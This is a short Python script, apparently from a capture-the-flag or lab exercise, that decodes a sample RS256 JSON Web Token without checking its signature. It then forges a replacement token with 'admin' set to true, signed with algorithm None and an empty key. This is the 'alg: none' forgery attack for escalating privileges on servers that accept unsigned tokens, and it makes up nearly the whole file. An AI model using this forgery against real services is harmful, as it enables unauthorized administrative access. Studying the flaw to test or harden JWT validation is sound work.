import jwt
token = 'eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InF3ZSIsImFkbWluIjpmYWxzZX0.hF2n1NW4l1X7DU9GqOo7eOUZCfsRhG10WLOyqA03HN7d4E04TVl8qwDGCZmy9RsnIIsC-wpk3OeZJOmVFtByBhB9RcslmpdKCCYWjPtVQ4OPD9dZPl9aCXwz3AQhSjnpho941cbTbiQ81QUCGDx-9smAFtdrUi3q-t4c6dFGrFIaXmHGj52k0mO6Qx56u8DUZzXYYPgzByAGieVhW9moBN_hATkY0z0haN6bYYKFh5Ocrg_1cxxdEjTVI4fZxPQDs_6ri3bO4KX6em7Jw1cSzAxhN3MuIdsK139ACfHATsywcXjYiKZx-_nMSYz8NTRda9V9oRLJbhYzNoVnud24Pw'
print(jwt.get_unverified_header(token))
print(jwt.decode(token, options={'verify_signature': False}))
header = {'alg': 'RS256', 'typ': 'JWT'}
payload = {'username': 'qwe', 'admin': True}
print(jwt.encode(payload, algorithm=None, key=''))